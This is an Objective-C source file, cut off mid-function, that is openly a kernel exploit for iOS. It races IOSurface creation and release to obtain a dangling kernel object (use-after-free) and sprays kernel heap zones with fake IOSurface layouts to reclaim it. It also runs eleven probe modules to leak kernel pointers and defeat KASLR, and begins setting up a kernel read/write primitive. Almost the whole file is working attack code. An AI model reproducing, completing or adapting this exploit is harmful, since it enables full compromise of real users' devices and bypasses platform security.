#import <Foundation/Foundation.h>
#import <IOSurface/IOSurfaceRef.h>
#import <IOKit/IOKitLib.h>
#import <IOKit/IOReturn.h>
#import <os/log.h>
#import <pthread.h>
#import <mach/mach.h>
#import <mach/mach_time.h>
#import <mach/mach_port.h>
#include <mach/mach_traps.h>
#include "handle_krw.h"
#include "iosurface_race.h"
#include "primitives.h"
#include "mach_exception_leak.h"
#include "kqueue_leak.h"
#include "procinfo_leak.h"
#include "creative_probes.h"
#include "crash_guard.h"
#include "uaf_type_confusion.h"
#include "kaslr_timing_oracle.h"
#include "iosurface_notify_uaf.h"

extern CFDictionaryRef IOSurfaceCopyAllValues(IOSurfaceRef surface);

#define kIOMasterPortDefault kIOMainPortDefault

#define HLOG(s, fmt, ...) do { \
    SPTM_LOG("[HKRW] " fmt, ##__VA_ARGS__); \
    if ((s)->logbuf_len < HANDLE_KRW_LOG_SIZE - 1) { \
        int _n = snprintf((s)->logbuf + (s)->logbuf_len, \
                          HANDLE_KRW_LOG_SIZE - (size_t)(s)->logbuf_len, \
                          "[HKRW] " fmt "\n", ##__VA_ARGS__); \
        if (_n > 0) { \
            int _avail = (int)(HANDLE_KRW_LOG_SIZE - 1 - (size_t)(s)->logbuf_len); \
            (s)->logbuf_len += (_n < _avail) ? _n : _avail; \
        } \
    } \
} while (0)

static uint64_t hkrw_time_ms(void) {
    return clock_gettime_nsec_np(CLOCK_MONOTONIC) / 1000000ULL;
}

#pragma mark - State

static IOSurfaceRef  g_fake_surface = NULL;
static IOSurfaceRef *g_spray_carriers = NULL;
static int           g_spray_count = 0;
static uint64_t      g_target_kaddr = 0;
static uint64_t      g_kobj_kaddr = 0;

#pragma mark - Surface Helpers

static NSDictionary *krw_surface_props(void) {
    return @{
        (id)kIOSurfaceWidth:           @(64),
        (id)kIOSurfaceHeight:          @(64),
        (id)kIOSurfaceBytesPerRow:     @(256),
        (id)kIOSurfaceBytesPerElement: @(4),
        (id)kIOSurfacePixelFormat:     @((uint32_t)'BGRA'),
    };
}

static IOSurfaceRef create_surface(void) {
    return IOSurfaceCreate((__bridge CFDictionaryRef)krw_surface_props());
}

#pragma mark - Handle Race

typedef struct {
    int                   thread_id;
    volatile bool        *running;
    IOSurfaceRef         *pool;
    pthread_mutex_t      *lock;
    int                   wins;
} handle_race_ctx_t;

static void *hkrw_racer_create(void *arg) {
    handle_race_ctx_t *ctx = (handle_race_ctx_t *)arg;

    while (*ctx->running) {
        int slot = (ctx->thread_id * 13 + arc4random()) % HANDLE_KRW_POOL_SIZE;

        IOSurfaceRef fresh = create_surface();
        if (!fresh) continue;

        pthread_mutex_lock(ctx->lock);
        IOSurfaceRef old = ctx->pool[slot];
        ctx->pool[slot] = fresh;
        pthread_mutex_unlock(ctx->lock);

        if (old) CFRelease(old);
        ctx->wins++;
    }
    return NULL;
}

static void *hkrw_racer_destroy(void *arg) {
    handle_race_ctx_t *ctx = (handle_race_ctx_t *)arg;

    while (*ctx->running) {
        int slot = (ctx->thread_id * 17 + arc4random()) % HANDLE_KRW_POOL_SIZE;

        pthread_mutex_lock(ctx->lock);
        IOSurfaceRef s = ctx->pool[slot];
        ctx->pool[slot] = NULL;
        pthread_mutex_unlock(ctx->lock);

        if (s) {
            uint32_t sid = IOSurfaceGetID(s);
            CFRelease(s);

            IOSurfaceRef reborn = create_surface();
            if (reborn) {
                uint32_t nid = IOSurfaceGetID(reborn);
                if (nid == sid && sid != 0) {
                    ctx->wins++;
                }
                pthread_mutex_lock(ctx->lock);
                IOSurfaceRef existing = ctx->pool[slot];
                ctx->pool[slot] = reborn;
                pthread_mutex_unlock(ctx->lock);
                if (existing) CFRelease(existing);
            }
        }
    }
    return NULL;
}

static bool run_handle_race(handle_krw_state_t *state,
                            IOSurfaceRef *out_dangling,
                            uint32_t *out_id) {
    IOSurfaceRef pool[HANDLE_KRW_POOL_SIZE] = {0};
    pthread_mutex_t lock = PTHREAD_MUTEX_INITIALIZER;

    for (int i = 0; i < HANDLE_KRW_POOL_SIZE; i++) {
        pool[i] = create_surface();
    }

    for (int attempt = 0; attempt < HANDLE_KRW_MAX_ATTEMPTS; attempt++) {
        state->race_attempts = attempt + 1;

        IOSurfaceRef saved[HANDLE_KRW_POOL_SIZE];
        uint32_t saved_ids[HANDLE_KRW_POOL_SIZE];
        memset(saved, 0, sizeof(saved));
        memset(saved_ids, 0, sizeof(saved_ids));

        pthread_mutex_lock(&lock);
        for (int i = 0; i < HANDLE_KRW_POOL_SIZE; i++) {
            if (pool[i]) {
                saved[i] = pool[i];
                CFRetain(saved[i]);
                saved_ids[i] = IOSurfaceGetID(saved[i]);
            }
        }
        pthread_mutex_unlock(&lock);

        volatile bool running = true;
        pthread_t threads[HANDLE_KRW_RACE_THREADS];
        handle_race_ctx_t ctxs[HANDLE_KRW_RACE_THREADS];

        for (int i = 0; i < HANDLE_KRW_RACE_THREADS; i++) {
            ctxs[i] = (handle_race_ctx_t){
                .thread_id = i, .running = &running,
                .pool = pool, .lock = &lock, .wins = 0,
            };
            if (i & 1) {
                pthread_create(&threads[i], NULL, hkrw_racer_destroy, &ctxs[i]);
            } else {
                pthread_create(&threads[i], NULL, hkrw_racer_create, &ctxs[i]);
            }
        }

        usleep(HANDLE_KRW_RACE_US);
        running = false;

        int total_wins = 0;
        for (int i = 0; i < HANDLE_KRW_RACE_THREADS; i++) {
            pthread_join(threads[i], NULL);
            total_wins += ctxs[i].wins;
        }
        state->race_wins += total_wins;

        HLOG(state, "attempt %d: %d wins", attempt + 1, total_wins);

        for (int i = 0; i < HANDLE_KRW_POOL_SIZE; i++) {
            if (!saved[i]) continue;
            uint32_t orig = saved_ids[i];
            if (orig == 0) { CFRelease(saved[i]); saved[i] = NULL; continue; }

            bool in_pool = false;
            pthread_mutex_lock(&lock);
            for (int j = 0; j < HANDLE_KRW_POOL_SIZE; j++) {
                if (pool[j] && IOSurfaceGetID(pool[j]) == orig) {
                    in_pool = true;
                    break;
                }
            }
            pthread_mutex_unlock(&lock);

            if (!in_pool) {
                IOSurfaceRef probe = IOSurfaceLookup(orig);
                if (!probe) {
                    HLOG(state, "★ DANGLING: slot=%d id=%u — lookup NULL (freed internally)",
                         i, orig);
                } else {
                    HLOG(state, "CANDIDATE: slot=%d id=%u (orphaned, lookup alive)",
                         i, orig);
                    CFRelease(probe);
                }

                *out_dangling = saved[i];
                *out_id = orig;
                saved[i] = NULL;
                state->dangling_captured = true;

                for (int k = 0; k < HANDLE_KRW_POOL_SIZE; k++) {
                    if (saved[k]) { CFRelease(saved[k]); saved[k] = NULL; }
                }
                pthread_mutex_lock(&lock);
                for (int k = 0; k < HANDLE_KRW_POOL_SIZE; k++) {
                    if (pool[k]) { CFRelease(pool[k]); pool[k] = NULL; }
                }
                pthread_mutex_unlock(&lock);
                return true;
            }
            CFRelease(saved[i]);
            saved[i] = NULL;
        }
    }

    for (int i = 0; i < HANDLE_KRW_POOL_SIZE; i++) {
        if (pool[i]) { CFRelease(pool[i]); pool[i] = NULL; }
    }
    return false;
}

#pragma mark - Spray with Fake IOSurface Layout

// On iOS 27.0.1, type-isolated kalloc zones mean:
//   - IOSurface kobj: kalloc_type<IOSurface>.1024
//   - OSData from IOSurfaceSetValue: kalloc_data — DIFFERENT zone
// Primary spray: new IOSurface objects (correct type zone).
// Secondary spray: OSData with fake layout (fallback if zones overlap).

#define HKRW_SURF_SPRAY_COUNT   512
#define HKRW_SPRAY_WIDTH        0x37
#define HKRW_SPRAY_HEIGHT       0x38

static NSDictionary *spray_surface_props(void) {
    return @{
        (id)kIOSurfaceWidth:           @(HKRW_SPRAY_WIDTH),
        (id)kIOSurfaceHeight:          @(HKRW_SPRAY_HEIGHT),
        (id)kIOSurfaceBytesPerRow:     @(HKRW_SPRAY_WIDTH * 4),
        (id)kIOSurfaceBytesPerElement: @(4),
        (id)kIOSurfacePixelFormat:     @((uint32_t)'BGRA'),
    };
}

static uint8_t *build_fake_iosurface(uint64_t target_addr, uint32_t spray_tag) {
    uint8_t *buf = (uint8_t *)calloc(1, IOSURF_KALLOC_ZONE);
    if (!buf) return NULL;

    for (size_t i = 0; i < IOSURF_KALLOC_ZONE; i += 8) {
        uint64_t pattern = 0x4141414141414141ULL;
        memcpy(buf + i, &pattern, 8);
    }

    uint32_t fake_id = 0xDEAD0000 | (spray_tag & 0xFFFF);
    memcpy(buf + IOSURF_OFF_SURFACEID, &fake_id, 4);

    uint32_t fake_w = HKRW_SPRAY_WIDTH;
    memcpy(buf + IOSURF_OFF_WIDTH, &fake_w, 4);

    uint32_t fake_h = HKRW_SPRAY_HEIGHT;
    memcpy(buf + IOSURF_OFF_HEIGHT, &fake_h, 4);

    uint64_t fake_alloc = 0x4000;
    memcpy(buf + IOSURF_OFF_ALLOCSIZE, &fake_alloc, 8);

    memcpy(buf + IOSURF_OFF_ADDRESS, &target_addr, 8);

    uint64_t zero = 0;
    memcpy(buf + IOSURF_OFF_PLANEINFO, &zero, 8);

    uint32_t planes = 1;
    memcpy(buf + IOSURF_OFF_PLANECOUNT, &planes, 4);

    return buf;
}

static IOSurfaceRef *g_type_spray = NULL;
static int           g_type_spray_count = 0;

static bool spray_for_realloc(handle_krw_state_t *state,
                              IOSurfaceRef dangling,
                              uint32_t dangling_id) {
    // ── Phase A: Release dangling ref to free kernel object ──
    HLOG(state, "releasing dangling ref (id=%u) to free kobj", dangling_id);
    CFRelease(dangling);
    g_fake_surface = NULL;

    sched_yield();

    // ── Phase B: IOSurface creation spray (PRIMARY — correct type zone) ──
    g_type_spray = (IOSurfaceRef *)calloc(HKRW_SURF_SPRAY_COUNT, sizeof(IOSurfaceRef));
    if (!g_type_spray) return false;

    NSDictionary *sp = spray_surface_props();
    int surf_ok = 0;
    for (int i = 0; i < HKRW_SURF_SPRAY_COUNT; i++) {
        g_type_spray[i] = IOSurfaceCreate((__bridge CFDictionaryRef)sp);
        if (g_type_spray[i]) {
            surf_ok++;
        } else if (i > 64) {
            break;
        }
    }
    g_type_spray_count = surf_ok;

    HLOG(state, "surface spray: %d/%d (type zone)", surf_ok, HKRW_SURF_SPRAY_COUNT);

    // ── Phase C: OSData spray (SECONDARY — fake IOSurface layout as fallback) ──
    g_spray_carriers = (IOSurfaceRef *)calloc(HANDLE_KRW_SPRAY_COUNT, sizeof(IOSurfaceRef));
    if (!g_spray_carriers) { g_spray_count = 0; goto detect; }

    for (int i = 0; i < HANDLE_KRW_SPRAY_COUNT; i++) {
        g_spray_carriers[i] = create_surface();
        if (!g_spray_carriers[i]) { g_spray_count = i; break; }
    }
    if (g_spray_count == 0) g_spray_count = HANDLE_KRW_SPRAY_COUNT;

    int data_ok = 0;
    for (int i = 0; i < g_spray_count; i++) {
        if (!g_spray_carriers[i]) continue;

        uint8_t *payload = build_fake_iosurface(0, (uint32_t)i);
        if (!payload) continue;

        NSData *data = [NSData dataWithBytesNoCopy:payload
                                            length:IOSURF_KALLOC_ZONE
                                      freeWhenDone:YES];
        char key[32];
        snprintf(key, sizeof(key), "hkrw_%d", i);
        IOSurfaceSetValue(g_spray_carriers[i],
                          (__bridge CFStringRef)[NSString stringWithUTF8String:key],
                          (__bridge CFTypeRef)data);
        data_ok++;
    }

    HLOG(state, "dual spray: %d surfaces + %d OSData", surf_ok, data_ok);

detect:
    // ── Phase D: Detection ──
    usleep(500);

    IOSurfaceRef check = IOSurfaceLookup(dangling_id);
    if (check) {
        int w = (int)IOSurfaceGetWidth(check);
        int h = (int)IOSurfaceGetHeight(check);

        HLOG(state, "Lookup(%u) alive: w=%d h=%d", dangling_id, w, h);

        if (w == HKRW_SPRAY_WIDTH && h == HKRW_SPRAY_HEIGHT) {
            HLOG(state, "★ SPRAY RECLAIMED via IOSurface creation (type zone hit)");
            g_fake_surface = check;
            return true;
        } else if (w != 64 || h != 64) {
            HLOG(state, "★ FIELD CORRUPTION: w=%d h=%d — spray hit", w, h);
            g_fake_surface = check;
            return true;
        } else {
            HLOG(state, "fields intact — force-release cycle...");
            CFRelease(check);

            IOSurfaceRef extra = IOSurfaceLookup(dangling_id);
            if (extra) {
                CFRelease(extra);
                CFRelease(extra);
                sched_yield();

                IOSurfaceRef *extra_surf = (IOSurfaceRef *)calloc(256, sizeof(IOSurfaceRef));
                if (extra_surf) {
                    int x = 0;
                    for (int i = 0; i < 256; i++) {
                        extra_surf[i] = IOSurfaceCreate((__bridge CFDictionaryRef)sp);
                        if (extra_surf[i]) x++;
                    }
                    HLOG(state, "extra surface spray: %d/256", x);

                    usleep(500);
                    IOSurfaceRef recheck = IOSurfaceLookup(dangling_id);
                    if (recheck) {
                        w = (int)IOSurfaceGetWidth(recheck);
                        h = (int)IOSurfaceGetHeight(recheck);
                        if (w == HKRW_SPRAY_WIDTH || h == HKRW_SPRAY_HEIGHT ||
                            w != 64 || h != 64) {
                            HLOG(state, "★ RECLAIMED after force-release: w=%d h=%d", w, h);
                            g_fake_surface = recheck;
                            for (int i = 0; i < 256; i++) {
                                if (extra_surf[i]) CFRelease(extra_surf[i]);
                            }
                            free(extra_surf);
                            return true;
                        }
                        g_fake_surface = recheck;
                    }

                    for (int i = 0; i < 256; i++) {
                        if (extra_surf[i]) CFRelease(extra_surf[i]);
                    }
                    free(extra_surf);
                }
            }
        }
    } else {
        HLOG(state, "★ Lookup(%u) returned NULL — surface freed, spray should have reclaimed",
             dangling_id);
    }

    return surf_ok > 0;
}

#pragma mark - KASLR Defeat (multi-probe)

static bool is_kernel_ptr(uint64_t val) {
    return (val & 0xFFFFFFF000000000ULL) == 0xFFFFFFF000000000ULL &&
           val > 0xFFFFFFF007000000ULL && val < 0xFFFFFFF800000000ULL;
}

static bool extract_slide(handle_krw_state_t *state, uint64_t val, const char *src) {
    uint64_t slide = val - 0xFFFFFFF007004000ULL;
    if (slide > 0 && slide < 0x100000000ULL && (slide & 0x3FFF) == 0) {
        HLOG(state, "KASLR via %s: ptr=0x%llx slide=0x%llx",
             src, (unsigned long long)val, (unsigned long long)slide);
        state->kernel_slide = slide;
        state->kernel_base = 0xFFFFFFF007004000ULL + slide;
        state->kobj_addr = val;
        state->kaslr_defeated = true;
        return true;
    }
    return false;
}

static bool kaslr_probe_kobject(handle_krw_state_t *state) {
    mach_port_t task = mach_task_self();
    mach_port_t host = mach_host_self();

    struct { mach_port_t port; const char *name; } targets[] = {
        { host,        "host" },
        { task,        "task" },
    };

    for (int i = 0; i < 2; i++) {
        natural_t ktype = 0;
        mach_vm_address_t kaddr = 0;
        kern_return_t kr = mach_port_kobject(task, targets[i].port,
                                              &ktype, (mach_vm_address_t *)&kaddr);
        HLOG(state, "kobject(%s): kr=0x%x type=%u addr=0x%llx",
             targets[i].name, kr, ktype, (unsigned long long)kaddr);
        if (kr == KERN_SUCCESS && kaddr != 0 && is_kernel_ptr(kaddr)) {
            state->kobj_addr = kaddr;
            HLOG(state, "★ kobject leak: %s → 0x%llx",
                 targets[i].name, (unsigned long long)kaddr);
            return true;
        }
    }

    mach_port_t clock_port = MACH_PORT_NULL;
    kern_return_t kr = host_get_clock_service(host, SYSTEM_CLOCK, &clock_port);
    if (kr == KERN_SUCCESS && clock_port != MACH_PORT_NULL) {
        natural_t ktype = 0;
        mach_vm_address_t kaddr = 0;
        kr = mach_port_kobject(task, clock_port, &ktype, (mach_vm_address_t *)&kaddr);
        HLOG(state, "kobject(clock): kr=0x%x type=%u addr=0x%llx",
             kr, ktype, (unsigned long long)kaddr);
        if (kr == KERN_SUCCESS && kaddr != 0 && is_kernel_ptr(kaddr)) {
            state->kobj_addr = kaddr;
            HLOG(state, "★ clock kobject leak → 0x%llx", (unsigned long long)kaddr);
            mach_port_deallocate(task, clock_port);
            return true;
        }
        mach_port_deallocate(task, clock_port);
    }

    return false;
}

static bool kaslr_probe_dyld_info(handle_krw_state_t *state) {
    struct task_dyld_info info = {};
    mach_msg_type_number_t count = TASK_DYLD_INFO_COUNT;
    kern_return_t kr = task_info(mach_task_self(), TASK_DYLD_INFO,
                                 (task_info_t)&info, &count);
    HLOG(state, "dyld_info: kr=0x%x addr=0x%llx size=0x%llx",
         kr, (unsigned long long)info.all_image_info_addr,
         (unsigned long long)info.all_image_info_size);
    if (kr == KERN_SUCCESS) {
        if (is_kernel_ptr(info.all_image_info_addr))
            return extract_slide(state, info.all_image_info_addr, "dyld_info.addr");
        if (is_kernel_ptr(info.all_image_info_size))
            return extract_slide(state, info.all_image_info_size, "dyld_info.size");
    }
    return false;
}

static bool kaslr_probe_ioregistry(handle_krw_state_t *state) {
    const char *classes[] = {
        "IOPlatformExpertDevice",
        "AppleARMPE",
        "IOSurfaceRoot",
        "AGXAccelerator",
        NULL
    };

    for (int c = 0; classes[c]; c++) {
        io_iterator_t iter = 0;
        kern_return_t kr = IOServiceGetMatchingServices(kIOMasterPortDefault,
            IOServiceMatching(classes[c]), &iter);
        if (kr != KERN_SUCCESS || !iter) continue;

        io_service_t svc;
        while ((svc = IOIteratorNext(iter))) {
            CFMutableDictionaryRef props = NULL;
            IORegistryEntryCreateCFProperties(svc, &props, kCFAllocatorDefault, 0);
            if (props) {
                CFDataRef data = CFPropertyListCreateData(kCFAllocatorDefault,
                    (CFPropertyListRef)props,
                    kCFPropertyListBinaryFormat_v1_0, 0, NULL);
                if (data) {
                    const uint8_t *bytes = CFDataGetBytePtr(data);
                    CFIndex len = CFDataGetLength(data);
                    for (CFIndex i = 0; i + 7 < len; i += 4) {
                        uint64_t val;
                        memcpy(&val, bytes + i, 8);
                        if (is_kernel_ptr(val)) {
                            if (extract_slide(state, val, classes[c])) {
                                CFRelease(data);
                                CFRelease(props);
                                IOObjectRelease(svc);
                                IOObjectRelease(iter);
                                return true;
                            }
                        }
                    }
                    CFRelease(data);
                }
                CFRelease(props);
            }
            IOObjectRelease(svc);
        }
        IOObjectRelease(iter);
    }
    return false;
}

static bool kaslr_probe_port_space(handle_krw_state_t *state) {
    mach_port_t task = mach_task_self();
    mach_port_name_array_t names = NULL;
    mach_msg_type_number_t names_cnt = 0;
    mach_port_type_array_t types = NULL;
    mach_msg_type_number_t types_cnt = 0;

    kern_return_t kr = mach_port_names(task, &names, &names_cnt, &types, &types_cnt);
    if (kr != KERN_SUCCESS) return false;

    HLOG(state, "port_space: %u ports", names_cnt);
    int scanned = 0;
    for (mach_msg_type_number_t i = 0; i < names_cnt && scanned < 64; i++) {
        if (!(types[i] & MACH_PORT_TYPE_SEND)) continue;
        natural_t ktype = 0;
        mach_vm_address_t kaddr = 0;
        kr = mach_port_kobject(task, names[i], &ktype, (mach_vm_address_t *)&kaddr);
        if (kr == KERN_SUCCESS && kaddr != 0) {
            scanned++;
            if (is_kernel_ptr(kaddr)) {
                HLOG(state, "★ port 0x%x type=%u → kaddr=0x%llx",
                     names[i], ktype, (unsigned long long)kaddr);
                state->kobj_addr = kaddr;
                vm_deallocate(task, (vm_address_t)names, names_cnt * sizeof(*names));
                vm_deallocate(task, (vm_address_t)types, types_cnt * sizeof(*types));
                return true;
            }
        }
    }

    vm_deallocate(task, (vm_address_t)names, names_cnt * sizeof(*names));
    vm_deallocate(task, (vm_address_t)types, types_cnt * sizeof(*types));
    return false;
}

static bool kaslr_probe_iosurface_props(handle_krw_state_t *state, IOSurfaceRef probe) {
    CFDictionaryRef all = IOSurfaceCopyAllValues(probe);
    if (!all) return false;

    CFDataRef data = CFPropertyListCreateData(kCFAllocatorDefault,
        (CFPropertyListRef)all, kCFPropertyListBinaryFormat_v1_0, 0, NULL);
    CFRelease(all);
    if (!data) return false;

    const uint8_t *bytes = CFDataGetBytePtr(data);
    CFIndex len = CFDataGetLength(data);
    bool found = false;

    for (CFIndex i = 0; i + 7 < len; i += 4) {
        uint64_t val;
        memcpy(&val, bytes + i, 8);
        if (is_kernel_ptr(val)) {
            found = extract_slide(state, val, "iosurface_props");
            if (found) break;
        }
    }

    CFRelease(data);
    return found;
}

static bool defeat_kaslr(handle_krw_state_t *state, IOSurfaceRef probe) {
    HLOG(state, "multi-probe KASLR defeat (11 modules, guarded)...");

    crash_guard_init();

    int w = (int)IOSurfaceGetWidth(probe);
    int h = (int)IOSurfaceGetHeight(probe);
    HLOG(state, "probe surface: w=0x%x h=0x%x alloc=%zu",
         w, h, IOSurfaceGetAllocSize(probe));

    if (w == HKRW_SPRAY_WIDTH && h == HKRW_SPRAY_HEIGHT) {
        HLOG(state, "spray reclaim confirmed (type zone)");
    }

    // ── Legacy probes 1–5 (guarded, 8s timeout each) ──

    HLOG(state, "[1/9] mach_port_kobject...");
    {
        __block handle_krw_state_t *st = state;
        guard_result_t gr = guarded_run("kobject", 8000, ^{
            return kaslr_probe_kobject(st);
        });
        if (gr.completed && state->kaslr_defeated) return true;
        if (gr.timed_out) HLOG(state, "  [1] TIMEOUT — skipped");
        if (gr.crashed)   HLOG(state, "  [1] CRASH sig=%d — skipped", gr.signal_caught);
    }

    HLOG(state, "[2/9] task_dyld_info...");
    {
        __block handle_krw_state_t *st = state;
        guard_result_t gr = guarded_run("dyld_info", 8000, ^{
            return kaslr_probe_dyld_info(st);
        });
        if (gr.completed && state->kaslr_defeated) return true;
        if (gr.timed_out) HLOG(state, "  [2] TIMEOUT — skipped");
        if (gr.crashed)   HLOG(state, "  [2] CRASH sig=%d — skipped", gr.signal_caught);
    }

    HLOG(state, "[3/9] IORegistry scan...");
    {
        __block handle_krw_state_t *st = state;
        guard_result_t gr = guarded_run("ioregistry", 8000, ^{
            return kaslr_probe_ioregistry(st);
        });
        if (gr.completed && state->kaslr_defeated) return true;
        if (gr.timed_out) HLOG(state, "  [3] TIMEOUT — skipped");
        if (gr.crashed)   HLOG(state, "  [3] CRASH sig=%d — skipped", gr.signal_caught);
    }

    HLOG(state, "[4/9] port space scan...");
    {
        __block handle_krw_state_t *st = state;
        guard_result_t gr = guarded_run("port_space", 8000, ^{
            return kaslr_probe_port_space(st);
        });
        if (gr.completed && state->kaslr_defeated) return true;
        if (gr.timed_out) HLOG(state, "  [4] TIMEOUT — skipped");
        if (gr.crashed)   HLOG(state, "  [4] CRASH sig=%d — skipped", gr.signal_caught);
    }

    HLOG(state, "[5/9] IOSurface property reflection...");
    {
        __block handle_krw_state_t *st = state;
        __block IOSurfaceRef p = probe;
        guard_result_t gr = guarded_run("iosurface_props", 8000, ^{
            return kaslr_probe_iosurface_props(st, p);
        });
        if (gr.completed && state->kaslr_defeated) return true;
        if (gr.timed_out) HLOG(state, "  [5] TIMEOUT — skipped");
        if (gr.crashed)   HLOG(state, "  [5] CRASH sig=%d — skipped", gr.signal_caught);
    }

    HLOG(state, "legacy 5 probes failed — trying extended modules...");

    // ── Module 6: Mach exception + thread_info + task_info (8 sub-probes) ──
    HLOG(state, "[6/9] mach_exception module (8 probes)...");
    {
        __block mach_exc_kaslr_result_t mex = {0};
        guard_result_t gr = guarded_run("mach_exception", 10000, ^{
            return kaslr_probe_mach_exception(&mex);
        });
        if (gr.completed && mex.kernel_slide != 0) {
            state->kernel_slide = mex.kernel_slide;
            state->kaslr_defeated = true;
            HLOG(state, "*** KASLR DEFEATED via mach_exception: slide=0x%llx src=%s",
                 (unsigned long long)mex.kernel_slide, mex.source);
            crash_guard_summary();
            return true;
        }
        if (gr.timed_out) HLOG(state, "  [6] TIMEOUT — skipped");
        else if (gr.crashed) HLOG(state, "  [6] CRASH sig=%d — skipped", gr.signal_caught);
        else HLOG(state, "  mach_exception: %d probes run, no leak", mex.probes_run);
    }

    // ── Module 7: kqueue/kevent (6 sub-probes) ──
    HLOG(state, "[7/9] kqueue_leak module (6 probes)...");
    {
        __block kqueue_leak_result_t kq = {0};
        guard_result_t gr = guarded_run("kqueue_leak", 10000, ^{
            return (bool)(kaslr_probe_kqueue(&kq) != 0);
        });
        if (gr.completed && kq.kernel_slide != 0) {
            state->kernel_slide = kq.kernel_slide;
            state->kaslr_defeated = true;
            HLOG(state, "*** KASLR DEFEATED via kqueue: slide=0x%llx src=%s",
                 (unsigned long long)kq.kernel_slide, kq.source);
            crash_guard_summary();
            return true;
        }
        if (gr.timed_out) HLOG(state, "  [7] TIMEOUT — skipped");
        else if (gr.crashed) HLOG(state, "  [7] CRASH sig=%d — skipped", gr.signal_caught);
        else HLOG(state, "  kqueue: %d probes tried, no leak", kq.probes_tried);
    }

    // ── Module 8: proc_info/sysctl (12 sub-probes) ──
    HLOG(state, "[8/9] procinfo_leak module (12 probes)...");
    {
        __block procinfo_leak_result_t pi = {0};
        guard_result_t gr = guarded_run("procinfo_leak", 10000, ^{
            return (bool)(kaslr_probe_procinfo(&pi) != 0);
        });
        if (gr.completed && pi.kernel_slide != 0) {
            state->kernel_slide = pi.kernel_slide;
            state->kaslr_defeated = true;
            HLOG(state, "*** KASLR DEFEATED via procinfo: slide=0x%llx src=%s",
                 (unsigned long long)pi.kernel_slide, pi.source);
            crash_guard_summary();
            return true;
        }
        if (gr.timed_out) HLOG(state, "  [8] TIMEOUT — skipped");
        else if (gr.crashed) HLOG(state, "  [8] CRASH sig=%d — skipped", gr.signal_caught);
        else HLOG(state, "  procinfo: %d probes tried, no leak", pi.probes_tried);
    }

    // ── Module 9: creative probes (10 sub-probes) ──
    HLOG(state, "[9/9] creative_probes module (10 probes)...");
    {
        __block creative_kaslr_result_t cr = {0};
        guard_result_t gr = guarded_run("creative_probes", 10000, ^{
            return kaslr_probe_creative(&cr);
        });
        if (gr.completed && cr.kernel_slide != 0) {
            state->kernel_slide = cr.kernel_slide;
            state->kaslr_defeated = true;
            HLOG(state, "*** KASLR DEFEATED via creative: slide=0x%llx leaks=%d",
                 (unsigned long long)cr.kernel_slide, cr.leak_count);
            crash_guard_summary();
            return true;
        }
        if (gr.timed_out) HLOG(state, "  [9] TIMEOUT — skipped");
        else if (gr.crashed) HLOG(state, "  [9] CRASH sig=%d — skipped", gr.signal_caught);
        else HLOG(state, "  creative: %d probes run, leaks=%d, no confirmed slide",
                  cr.probes_run, cr.leak_count);
    }

    // ── Module 10: UAF type confusion (6 sub-probes, own UAF trigger) ──
    HLOG(state, "[10/10] uaf_type_confusion module (6 probes)...");
    {
        __block uaf_tc_result_t tc = {0};
        guard_result_t gr = guarded_run("uaf_type_confusion", 15000, ^{
            return (bool)(kaslr_probe_uaf_confusion(&tc) != 0);
        });
        if (gr.completed && tc.kaslr_defeated) {
            state->kernel_slide = tc.kernel_slide;
            state->kernel_base = 0xFFFFFFF007004000ULL + tc.kernel_slide;
            state->kaslr_defeated = true;
            HLOG(state, "*** KASLR DEFEATED via uaf_tc: slide=0x%llx base=0x%llx src=%s",
                 (unsigned long long)tc.kernel_slide,
                 (unsigned long long)state->kernel_base, tc.source);
            crash_guard_summary();
            return true;
        }
        if (gr.timed_out) HLOG(state, "  [10] TIMEOUT — skipped");
        else if (gr.crashed) HLOG(state, "  [10] CRASH sig=%d — skipped", gr.signal_caught);
        else HLOG(state, "  uaf_tc: %d probes run, leaks=%d, confusion=%s",
                  tc.probes_run, tc.leaks_found,
                  tc.type_confusion_possible ? "YES" : "no");
    }

    // ── Module 11: Timing oracle (4 syscall probes × N slides) ──
    HLOG(state, "[11/11] timing oracle (4 probes × candidate slides)...");
    {
        __block timing_oracle_result_t to = {0};
        guard_result_t gr = guarded_run("timing_oracle", 30000, ^{
            return (bool)(kaslr_probe_timing_oracle(&to) != 0);
        });
        if (gr.completed && to.kaslr_defeated) {
            state->kernel_slide = to.kernel_slide;
            state->kernel_base = 0xFFFFFFF007004000ULL + to.kernel_slide;
            state->kaslr_defeated = true;
            HLOG(state, "*** KASLR DEFEATED via timing: slide=0x%llx base=0x%llx method=%s",
                 (unsigned long long)to.kernel_slide,
                 (unsigned long long)state->kernel_base, to.method);
            crash_guard_summary();
            return true;
        }
        if (gr.timed_out) HLOG(state, "  [11] TIMEOUT — skipped");
        else if (gr.crashed) HLOG(state, "  [11] CRASH sig=%d — skipped", gr.signal_caught);
        else HLOG(state, "  timing: %d candidates tested, outliers=%d, best_z=%.2f",
                  to.candidates_tested, to.outliers_found,
                  to.outliers_found > 0 ? to.best.z_score : 0.0);
    }

    crash_guard_summary();
    HLOG(state, "all 11 modules (48+ probes) failed — KASLR not defeated");
    return false;
}

#pragma mark - Kernel R/W via Fake IOSurface

static IOSurfaceRef g_rw_surface = NULL;
static int          g_rw_carrier_idx = -1;

static bool setup_rw_primitive(handle_krw_state_t *state) {
    HLOG(state, "setting up R/W primitive...");
    HLOG(state, "  kernel_base=0x%llx slide=0x%llx",
         (unsigned long long)state->kernel_base,
         (unsigned long long)state->kernel_slide);

    uint64_t test_addr = state->kernel_base;

    // ── Strategy A: OSData spray with fake IOSurface layout ──
    // NOTE: On iOS 27.0.1, IOSurface is in kalloc_type<IOSurface>.1024
    // while OSData goes into kalloc_data — these are SEPARATE zones.
    // This spray is unlikely to reclaim the freed IOSurface slot,
    // but we try anyway in case zone merging occurs.

    int sprayed = 0;
    for (int i = 0; i < g_spray_count; i++) {
        if (!g_spray_carriers[i]) continue;

        uint8_t *payload = build_fake_iosurface(test_addr, (uint32_t)i);
        if (!payload) continue;

        NSData *data = [NSData dataWithBytesNoCopy:payload
                                            length:IOSURF_KALLOC_ZONE
                                      freeWhenDone:YES];

        char key[32];
        snprintf(key, sizeof(key), "hkrw_rw_%d", i);
        IOSurfaceSetValue(g_spray_carriers[i],
                          (__bridge CFStringRef)[NSString stringWithUTF8String:key],
                          (__bridge CFTypeRef)data);
        sprayed++;
    }
    HLOG(state, "  OSData spray: %d payloads (kalloc_data — may not hit type zone)", sprayed);

    usleep(500);

    // ── Check: did the fake layout reclaim the kernel object? ──
    if (g_fake_surface) {
        kern_return_t kr = IOSurfaceLock(g_fake_surface, kIOSurfaceLockReadOnly, NULL);
        if (kr == kIOReturnSuccess) {
            void *base = IOSurfaceGetBaseAddress(g_fake_surface);
